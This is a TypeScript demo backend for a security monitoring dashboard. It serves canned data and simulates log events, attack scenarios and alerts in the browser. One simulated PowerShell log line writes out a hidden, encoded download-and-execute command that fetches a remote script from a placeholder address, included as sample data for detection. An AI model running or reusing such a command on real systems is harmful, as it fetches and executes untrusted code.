// this is made by Adam Iskandar @adamiiskandr
// Static-demo backend: serves a snapshot of a real Alixer run and applies changes in memory (lost on reload).
import D from "./demo-data.json";
const MON = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
const delta = Date.now() - 30000 - Math.max(...Object.values<any>((D as any).events).map(e => Date.parse(e.timestamp)));
const iso = (ms: number) => new Date(Math.min(ms + delta, Date.now())).toISOString().replace(/\.\d+Z$/, "Z");
const shiftStr = (s: string) => s.replace(/\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d(?:\.\d+)?(?:Z|\+00:00)/g, m => iso(Date.parse(m.replace(/\+00:00$/, "Z"))))
  .replace(/\b(Dec) {1,2}(\d{1,2}) (\d\d:\d\d:\d\d)\b/g, (_m, _d, dd, tm) => { const d = new Date(iso(Date.parse(`2026-12-${dd.padStart(2, "0")}T${tm}Z`)));
    return `${MON[d.getUTCMonth()]} ${String(d.getUTCDate()).padStart(2, "0")} ${d.toISOString().slice(11, 19)}`; });
const walk = (x: any): any => typeof x === "string" ? shiftStr(x) : Array.isArray(x) ? x.map(walk) : x && typeof x === "object" ? Object.fromEntries(Object.entries(x).map(([k, v]) => [k, walk(v)])) : x;
const db: any = walk(D);
const now = () => new Date().toISOString();
const uid = () => crypto.randomUUID();
const noop = (): any => undefined;
const page = (a: any[], q: URLSearchParams) => { const l = +(q.get("limit") ?? 50), o = +(q.get("offset") ?? 0); return { total: a.length, limit: l, offset: o, items: a.slice(o, o + l) }; };
const hit = (e: any, q: URLSearchParams) => ["source_ip", "destination_ip", "username", "hostname", "event_type", "category", "severity"].every(k => !q.get(k) || e[k] === q.get(k))
  && (!q.get("q") || e.message.toLowerCase().includes(q.get("q")!.toLowerCase()));
const listItem = (e: any) => { const { raw_log, metadata, alerts, process_name, parser_name, parser_version, parse_status, ...r } = e; return r; };
const sync = (id: string, ch: any) => { Object.assign(db.alerts[id], ch); Object.assign(db.alertList.items.find((a: any) => a.id === id), ch); };
const note = (u: string) => ({ id: uid(), author: "admin", note: u, created_at: now() });
const tiLookup = (ip: string) => [{ provider: "abuseipdb", status: "ok", flagged: ip === "203.0.113.50", cached: false, checked_at: now(), indicator: ip,
  result: { abuse_confidence_score: ip === "203.0.113.50" ? 97 : 0, total_reports: ip === "203.0.113.50" ? 41 : 0, note: "DEMO: canned result, no real provider was contacted" }, disclaimer: "External reputation data is context, not proof." }];

type H = (m: RegExpMatchArray, q: URLSearchParams, b: any) => any;
const ROUTES: [string, RegExp, H][] = [
  ["GET", /^\/auth\/session$/, () => ({ user: db.me, csrf_token: "demo" })], ["POST", /^\/auth\/login$/, () => ({ user: db.me, csrf_token: "demo" })], ["POST", /^\/auth\/logout$/, noop],
  ["GET", /^\/dashboard\/summary$/, (_, q) => liveDash(q)],
  ["GET", /^\/events$/, (_, q) => page(Object.values<any>(db.events).filter(e => hit(e, q)).sort((a, b) => b.timestamp.localeCompare(a.timestamp)).map(listItem), q)],
  ["GET", /^\/events\/([^/]+)$/, m => db.events[m[1]]],
  ["GET", /^\/alerts$/, (_, q) => page(db.alertList.items.filter((a: any) => ["status", "severity", "rule_key"].every(k => !q.get(k) || a[k] === q.get(k))), q)],
  ["GET", /^\/alerts\/([^/]+)$/, m => db.alerts[m[1]]],
  ["PATCH", /^\/alerts\/([^/]+)$/, (m, _, b) => { sync(m[1], b.assignee_id ? { ...b, assignee: "admin" } : b); return db.alertList.items.find((a: any) => a.id === m[1]); }],
  ["POST", /^\/alerts\/([^/]+)\/notes$/, (m, _, b) => { const n = note(b.note); db.alerts[m[1]].notes.push(n); return n; }],
  ["GET", /^\/incidents$/, () => db.incidentList], ["GET", /^\/incidents\/([^/]+)$/, m => db.incidents[m[1]]],
  ["POST", /^\/incidents$/, (_, __, b) => { const al = b.alert_ids.map((i: string) => db.alertList.items.find((a: any) => a.id === i)); const id = uid();
    const inc = { id, title: b.title, description: b.description ?? "", severity: b.severity ?? al[0]?.severity ?? "medium", status: "open", assignee: null, assignee_id: null,
      affected_assets: [...new Set(al.flatMap((a: any) => Object.values(a.group_values).filter(Boolean)))], resolution_notes: null, opened_at: now(), closed_at: null, alert_count: al.length };
    db.incidents[id] = { ...inc, alerts: al, timeline: [{ time: now(), type: "status_change", text: "Incident created" }, ...al.map((a: any) => ({ time: now(), type: "alert_linked", text: `Alert linked: ${a.title} (${a.severity})` }))] };
    db.incidentList.items.unshift(inc); db.incidentList.total++; return inc; }],
  ["PATCH", /^\/incidents\/([^/]+)$/, (m, _, b) => { const i = db.incidents[m[1]]; Object.assign(i, b, b.assignee_id ? { assignee: "admin" } : {}, b.status === "closed" ? { closed_at: now() } : {});
    Object.assign(db.incidentList.items.find((x: any) => x.id === m[1]), b); if (b.status) i.timeline.push({ time: now(), type: "status_change", text: `Updated: status → ${b.status}` }); return i; }],
  ["POST", /^\/incidents\/([^/]+)\/notes$/, (m, _, b) => { db.incidents[m[1]].timeline.push({ time: now(), type: "note", text: b.note, author: "admin" }); return note(b.note); }],
  ["GET", /^\/rules$/, () => db.rules],
  ["PATCH", /^\/rules\/([^/]+)$/, (m, _, b) => { const r = db.rules.find((x: any) => x.rule_id === m[1]); Object.assign(r, b); return r; }],
  ["POST", /^\/rules\/([^/]+)\/test$/, m => ({ rule_id: m[1], would_create_or_update: db.alertList.items.filter((a: any) => a.rule_key === m[1]).length, matches: [] })],
  ["GET", /^\/sources$/, () => db.sources], ["GET", /^\/sources\/parsers$/, () => db.parsers], ["GET", /^\/ingest\/jobs$/, () => db.jobs],
  ["POST", /^\/sources$/, (_, __, b) => { const s = { id: uid(), parser_version: "1.0.0", status: "unverified", last_event_at: null, accepted_count: 0, rejected_count: 0, total_count: 0, ...b }; db.sources.push(s); return s; }],
  ["POST", /^\/ingest\/files$/, () => ({ jobs: [] })],
  ["GET", /^\/threat-intel\/providers$/, () => db.tiProviders], ["GET", /^\/threat-intel\/indicators$/, () => db.tiIndicators], ["GET", /^\/threat-intel\/history$/, () => db.tiHistory],
  ["POST", /^\/threat-intel\/lookup$/, (_, __, b) => ({ indicator: b.indicator, results: tiLookup(b.indicator) })],
  ["PUT", /^\/threat-intel\/providers\/([^/]+)$/, m => { db.tiProviders.find((p: any) => p.provider === m[1]).configured = true; }],
  ["DELETE", /^\/threat-intel\/providers\/([^/]+)$/, m => { db.tiProviders.find((p: any) => p.provider === m[1]).configured = false; }],
  ["POST", /^\/threat-intel\/providers\/([^/]+)\/test$/, m => ({ provider: m[1], status: "ok", ok: true })],
  ["POST", /^\/threat-intel\/indicators$/, (_, __, b) => { const r = { id: uid(), indicator: b.indicator, provider: "local", status: "ok", flagged: true, note: b.note, checked_at: now(), result: {} }; db.tiIndicators.unshift(r); return r; }],
  ["DELETE", /^\/threat-intel\/indicators\/([^/]+)$/, m => { db.tiIndicators = db.tiIndicators.filter((i: any) => i.id !== m[1]); }],
  ["GET", /^\/reports\/types$/, () => db.reportTypes],
  ["GET", /^\/reports$/, (_, q) => db.reports[q.get("type") ?? "summary"] ?? db.reports.summary],
  ["GET", /^\/users$/, () => db.users],
  ["POST", /^\/users$/, (_, __, b) => { const u = { id: uid(), username: b.username, email: b.email, role: b.role, status: "active" }; db.users.push(u); return u; }],
  ["PATCH", /^\/users\/([^/]+)$/, (m, _, b) => Object.assign(db.users.find((u: any) => u.id === m[1]), b)],
  ["POST", /^\/users\/([^/]+)\/reset-token$/, () => ({ token: "demo-" + uid().slice(0, 18), expires_in_minutes: 30 })],
  ["GET", /^\/admin\/settings$/, () => db.settings], ["GET", /^\/admin\/audit$/, (_, q) => ({ ...db.audit, items: db.audit.items.filter((a: any) => !q.get("action") || a.action === q.get("action")) })],
  ["POST", /^\/admin\/retention\/run$/, (_, q) => ({ dry_run: q.get("dry_run") !== "false", result: { events_deleted: 0, raw_logs_redacted: 0, audit_records_deleted: 0 } })],
  ["GET", /^\/api-keys$/, () => db.keys], ["POST", /^\/api-keys$/, (_, __, b) => ({ id: uid(), name: b.name, api_key: "alx_demo_" + uid().replace(/-/g, "") })], ["POST", /^\/api-keys\/[^/]+\/revoke$/, noop],
  ["POST", /^\/auth\/change-password$/, noop],
];

export function demoCall(path: string, init: RequestInit = {}): Promise<any> {
  const u = new URL(path, "http://demo"), m = (init.method ?? "GET").toUpperCase();
  for (const [meth, re, fn] of ROUTES) { const x = u.pathname.match(re); if (meth === m && x) { try { return Promise.resolve(structuredClone(fn(x, u.searchParams, typeof init.body === "string" ? JSON.parse(init.body) : {}))); } catch (e) { return Promise.reject(e); } } }
  return Promise.reject(new Error("Not available in the static demo"));
}

const save = (name: string, mime: string, text: string) => { const a = document.createElement("a"); a.href = URL.createObjectURL(new Blob([text], { type: mime })); a.download = name; a.click(); };
const csv = (rows: any[][]) => rows.map(r => r.map(c => `"${String(c ?? "").replace(/"/g, '""')}"`).join(",")).join("\n");
function download(href: string) {
  const u = new URL(href, "http://demo"), q = u.searchParams, fmt = q.get("format");
  if (u.pathname.endsWith("/reports")) { const r = db.reports[q.get("type") ?? "summary"] ?? db.reports.summary;
    if (fmt === "pdf") return alert("PDF export is rendered by the server in the full deployment. In this static demo, choose CSV or JSON.");
    return fmt === "json" ? save("alixer-report.json", "application/json", JSON.stringify(r, null, 2))
      : save("alixer-report.csv", "text/csv", csv([["Report", r.title], ["Period (UTC)", r.period.since, r.period.until], ...Object.entries(r.summary), ...r.sections.flatMap((s: any) => [[], [s.heading], s.columns, ...s.rows])])); }
  const evs = Object.values<any>(db.events).filter(e => hit(e, q));
  fmt === "json" ? save("events.json", "application/json", JSON.stringify(evs, null, 2)) : save("events.csv", "text/csv", csv([["timestamp", "hostname", "source_ip", "event_type", "message", "raw_log"], ...evs.map(e => [e.timestamp, e.hostname, e.source_ip, e.event_type, e.message, e.raw_log])]));
}

// ---------------- live simulator: streams events, runs attack scenarios, fires alerts ----------------
let live = true, acts: (() => boolean)[] = [], seq = 1000;
const stamps: number[] = [];
const rnd = <T,>(a: T[]): T => a[Math.floor(Math.random() * a.length)];
const nowIso = () => new Date().toISOString().replace(/\.\d+Z$/, "Z");
const srcId = (t: string) => (db.sources.find((x: any) => x.source_type === t) ?? db.sources[0]).id;
function mk(k: string, o: any = {}) {
  const t = nowIso(), n = ++seq, d = new Date(), M = `${MON[d.getUTCMonth()]} ${String(d.getUTCDate()).padStart(2, "0")} ${t.slice(11, 19)}`, h = o.host, ip = o.ip, port = o.port ?? 20000 + (n % 40000);
  const J = (id: number, extra: any) => JSON.stringify({ EventID: id, TimeCreated: t, Computer: h, ...extra });
  const K: any = {
    ssh_fail: ["linux", "ssh_login_failed", "authentication", "medium", `${M} ${h} sshd[${n}]: Failed password for ${o.user} from ${ip} port ${port} ssh2`, "linux_auth", `Failed password for ${o.user}`],
    ssh_ok: ["linux", "ssh_login_success", "authentication", "informational", `${M} ${h} sshd[${n}]: Accepted password for ${o.user} from ${ip} port ${port} ssh2`, "linux_auth", `Accepted password for ${o.user}`],
    fw_allow: ["firewall", "firewall_allow", "network", "informational", `${t} host=${h} action=allow proto=tcp src=${ip} dst=192.0.2.10 dpt=${port}`, "firewall_kv", `ALLOW tcp ${ip} -> 192.0.2.10:${port}`],
    fw_deny: ["firewall", "firewall_deny", "network", "low", `${t} host=${h} action=deny proto=tcp src=${ip} dst=10.0.0.5 dpt=${port}`, "firewall_kv", `DENY tcp ${ip} -> 10.0.0.5:${port}`],
    ps_ok: ["windows", "powershell_script_block", "execution", "informational", J(4104, { TargetUserName: o.user, ScriptBlockText: "Get-ChildItem C:\\Reports" }), "windows_json", "Get-ChildItem C:\\Reports"],
    ps_bad: ["windows", "powershell_suspicious", "execution", "high", J(4104, { TargetUserName: o.user, ScriptBlockText: "powershell -nop -w hidden -enc SQBFAFgA; IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.200/p.ps1')" }), "windows_json", "powershell -nop -w hidden -enc SQBFAFgA; IEX ... DownloadString"],
    malware: ["windows", "malware_detected", "malware", "critical", J(1116, { Message: "Malware detected: Trojan:Win32/Simulated (EICAR test)" }), "windows_json", "Malware detected: Trojan:Win32/Simulated (EICAR test)"],
  };
  const [st, et, cat, sev, raw, parser, msg] = K[k];
  return { id: uid(), timestamp: t, received_at: t, source_id: srcId(st), source_type: st, hostname: h, source_ip: ip ?? null, destination_ip: k.startsWith("fw") ? (k === "fw_deny" ? "10.0.0.5" : "192.0.2.10") : null,
    username: o.user ?? null, category: cat, event_type: et, severity: sev, application: st === "linux" ? "sshd" : st === "windows" ? "Windows" : "firewall", message: msg, raw_log: raw,
    metadata: { original_timestamp: t, timezone_assumed: "UTC", ...(o.port || k.startsWith("fw") ? { dest_port: port } : {}) }, process_name: null, parser_name: parser, parser_version: "1.0.0", parse_status: "success", alerts: [] as any[] };
}
function add(e: any) {
  db.events[e.id] = e; stamps.push(Date.now());
  const s = db.sources.find((x: any) => x.id === e.source_id); if (s) { s.accepted_count++; s.total_count++; s.last_event_at = e.timestamp; s.status = "active"; }
  const ks = Object.keys(db.events); if (ks.length > 4000) { const old = ks.sort((a, b) => db.events[a].timestamp.localeCompare(db.events[b].timestamp)).slice(0, 500); old.forEach(k => delete db.events[k]); }
  return e;
}
const toasts: HTMLElement[] = [];
function toast(a: any) {
  const b = document.createElement("button"); b.textContent = `${a.severity === "critical" ? "▲▲" : a.severity === "high" ? "▲" : "●"} ${a.severity.toUpperCase()} · ${a.rule_key} · ${a.title.split(": ")[0]}`;
  b.style.cssText = "display:block;margin-top:6px;background:#4a1d1d;color:#fecaca;border:1px solid #ef4444;border-radius:6px;padding:8px 12px;font:13px system-ui;cursor:pointer;box-shadow:0 4px 16px #000a";
  b.onclick = () => { location.hash = `#/alerts/${a.id}`; b.remove(); };
  const box = document.getElementById("demo-toasts")!; box.append(b); toasts.push(b); setTimeout(() => b.remove(), 9000);
}
function fire(rk: string, gv: any, evs: any[], why: string) {
  const r = db.rules.find((x: any) => x.rule_id === rk), id = uid(), t = nowIso();
  const a = { id, rule_key: rk, rule_version: r.version, title: `${r.name}: ` + Object.entries(gv).map(([k, v]) => `${k}=${v}`).join(", "), severity: r.severity, status: "new", group_values: gv, first_seen: evs[0].timestamp, last_seen: t,
    event_count: evs.length, assignee_id: null, assignee: null, description: why + " Alerts reflect events observed in the same group and time window; temporal proximity is not evidence of causation." };
  db.alertList.items.unshift(a); db.alertList.total++;
  db.alerts[id] = { ...a, context: { rule_id: rk, rule_version: r.version, definition: r.definition }, enrichment: [], evidence: [...evs], evidence_truncated: false, related_alerts: [],
    correlation_note: "Related by shared entity and time proximity only; this does not establish causation.", notes: [], incidents: [] };
  evs.forEach(e => e.alerts = [{ id, title: a.title, severity: a.severity, rule_key: rk }]); toast(a); return id;
}
function bump(id: string, e: any) { const d = db.alerts[id]; d.evidence.push(e); e.alerts = [{ id, title: d.title, severity: d.severity, rule_key: d.rule_key }]; sync(id, { event_count: d.evidence.length, last_seen: nowIso() }); }
const SCN: Record<string, () => () => boolean> = {
  brute: () => { const ip = rnd(["203.0.113.", "198.51.100."]) + (10 + Math.floor(Math.random() * 200)), host = rnd(["server01", "server02"]), U = ["root", "admin", "oracle", "ubuntu"], evs: any[] = []; let i = 0, al = "";
    return () => { for (let j = 0; j < 2; j++) { if (i < 16) { const e = add(mk("ssh_fail", { ip, host, user: U[i % 4] })); evs.push(e); i++; if (i === 10) al = fire("ALX-003", { source_ip: ip, hostname: host }, evs, `10 events matching ssh_login_failed from ${ip} to ${host} within 300s (threshold 10).`); else if (al) bump(al, e); }
      else { const e = add(mk("ssh_ok", { ip, host, user: "admin" })); fire("ALX-002", { source_ip: ip, hostname: host }, [...evs, e], `${evs.length} failed logins then a success from ${ip} to ${host} within 600s.`); return true; } } return false; }; },
  scan: () => { const ip = "192.0.2." + (80 + Math.floor(Math.random() * 19)), evs: any[] = []; let i = 0, al = "";
    return () => { for (let j = 0; j < 3 && i < 22; j++, i++) { const e = add(mk("fw_deny", { ip, host: "fw01", port: 1000 + i * 7 })); evs.push(e); if (i === 14) al = fire("ALX-009", { source_ip: ip }, evs, `15 distinct destination ports denied for ${ip} within 60s (threshold 15).`); else if (al) bump(al, e); } return i >= 22; }; },
  ps: () => () => { const h = rnd(["WS01", "WS02"]); add(mk("ps_ok", { host: h, user: "alice" })); const e = add(mk("ps_bad", { host: h, user: "svc_backup" })); fire("ALX-008", { hostname: h, username: "svc_backup" }, [e], "PowerShell script block contains encoded/download/hidden-window indicators."); return true; },
  mal: () => () => { const h = rnd(["WS01", "WS02", "WS03"]); const e = add(mk("malware", { host: h })); fire("ALX-012", { hostname: h }, [e], "Endpoint protection reported malware."); return true; },
};
const startScenario = (k?: string) => acts.push(SCN[k ?? rnd(["brute", "brute", "scan", "ps", "mal"])]());
function tick() {
  if (!live) return;
  for (let i = 0, n = 1 + Math.floor(Math.random() * 3); i < n; i++) {
    const k = rnd(["fw_allow", "fw_allow", "ssh_ok", "ps_ok"]);
    add(mk(k, k === "fw_allow" ? { ip: "10.0.0." + (20 + Math.floor(Math.random() * 12)), host: "fw01", port: rnd([443, 443, 80, 53]) } : k === "ssh_ok" ? { ip: "10.0.0." + (20 + Math.floor(Math.random() * 12)), host: "server01", user: rnd(["alice", "bob", "carol"]) } : { host: "WS01", user: "alice" }));
  }
  acts = acts.filter(f => !f()); if (acts.length < 2 && Math.random() < 0.08) startScenario();
}
function liveDash(q: URLSearchParams) {
  const r = q.get("range") ?? "24h", until = r === "custom" && q.get("until") ? Date.parse(q.get("until")!) : Date.now(), M: any = { "15m": 15, "1h": 60, "24h": 1440, "7d": 10080 };
  const since = r === "custom" && q.get("since") ? Date.parse(q.get("since")!) : until - (M[r] ?? 1440) * 60000, span = until - since;
  const iv = q.get("interval") ?? (span <= 7.2e6 ? "minute" : span <= 2.592e8 ? "hour" : "day"), step = ({ minute: 6e4, hour: 36e5, day: 864e5 } as any)[iv], suf = ({ minute: ":00Z", hour: ":00:00Z", day: "T00:00:00Z" } as any)[iv], len = ({ minute: 16, hour: 13, day: 10 } as any)[iv];
  const key = (t: number) => new Date(t).toISOString().slice(0, len) + suf, tl: any = {};
  for (let t = Math.floor(since / step) * step; t <= until; t += step) tl[key(t)] = 0;
  const evs = Object.values<any>(db.events).filter(e => { const t = Date.parse(e.timestamp); return t >= since && t <= until; });
  const top = (f: string) => Object.entries(evs.reduce((m: any, e) => (e[f] ? (m[e[f]] = (m[e[f]] ?? 0) + 1, m) : m), {})).sort((a: any, b: any) => b[1] - a[1]).slice(0, 10);
  evs.forEach(e => { const k = key(Date.parse(e.timestamp)); if (k in tl) tl[k]++; });
  const al = db.alertList.items.filter((a: any) => { const t = Date.parse(a.first_seen); return t >= since && t <= until; }), sev: any = {}; al.forEach((a: any) => sev[a.severity] = (sev[a.severity] ?? 0) + 1);
  return { ...db.dash, range: { since: new Date(since).toISOString(), until: new Date(until).toISOString(), interval: iv, timezone: "UTC" }, contains_simulated_data: true, simulated_event_count: evs.length,
    kpis: { total_events: evs.length, alerts: al.length, critical_alerts: sev.critical ?? 0, high_alerts: sev.high ?? 0, active_incidents: db.incidentList.items.filter((i: any) => !["resolved", "closed"].includes(i.status)).length, monitored_sources: db.sources.length },
    events_over_time: Object.entries(tl).map(([bucket, count]) => ({ bucket, count })), alerts_by_severity: ["critical", "high", "medium", "low", "informational"].map(s => ({ severity: s, count: sev[s] ?? 0 })),
    top_source_ips: { ...db.dash.top_source_ips, items: top("source_ip").map(([ip, count]) => ({ ip, count })) }, top_targeted_hosts: { ...db.dash.top_targeted_hosts, items: top("hostname").map(([hostname, count]) => ({ hostname, count })) },
    recent_alerts: al.slice(0, 8).map((a: any) => ({ id: a.id, title: a.title, severity: a.severity, status: a.status, rule_key: a.rule_key, first_seen: a.first_seen, hostname: a.group_values.hostname ?? null })),
    sources: db.sources.map((x: any) => ({ id: x.id, name: x.name, status: x.status, simulated: true, last_event_at: x.last_event_at })) };
}
export function startDemoChrome() {
  const b = document.createElement("div"); b.style.cssText = "background:#3a2f0b;color:#fde68a;border-bottom:1px solid #eab308;padding:4px 12px;font:12px system-ui;display:flex;gap:12px;align-items:center;flex-wrap:wrap;justify-content:center";
  const dot = document.createElement("span"), txt = document.createElement("span"), mkb = (t: string, f: () => void) => { const x = document.createElement("button"); x.textContent = t; x.onclick = f; x.style.cssText = "background:#16284a;color:#e2e8f0;border:1px solid #22d3ee;border-radius:5px;padding:2px 10px;font:12px system-ui;cursor:pointer"; return x; };
  dot.textContent = "● LIVE"; dot.style.cssText = "color:#86efac;font-weight:700;animation:dpulse 1.2s infinite";
  const st = document.createElement("style"); st.textContent = "@keyframes dpulse{50%{opacity:.35}}@media(prefers-reduced-motion:reduce){*{animation:none!important}}"; document.head.append(st);
  const pause = mkb("Pause live", () => { live = !live; pause.textContent = live ? "Pause live" : "Resume live"; dot.textContent = live ? "● LIVE" : "❚❚ PAUSED"; });
  b.append(dot, txt, mkb("⚡ Trigger an attack", () => startScenario()), pause, document.createTextNode("Simulated data in your browser; nothing is sent anywhere or saved."));
  document.body.prepend(b);
  const tb = document.createElement("div"); tb.id = "demo-toasts"; tb.style.cssText = "position:fixed;right:14px;bottom:14px;z-index:99;max-width:min(420px,90vw)"; document.body.append(tb);
  setInterval(() => { const c = Date.now() - 60000; while (stamps.length && stamps[0] < c) stamps.shift(); txt.textContent = `${stamps.length} events/min · ${db.alertList.total} alerts`; }, 1000);
  setInterval(tick, 1000); setTimeout(() => startScenario("brute"), 4000);
  document.addEventListener("click", e => { const a = (e.target as HTMLElement).closest("a[href^='/api/v1/']"); if (a) { e.preventDefault(); download(a.getAttribute("href")!); } });
}
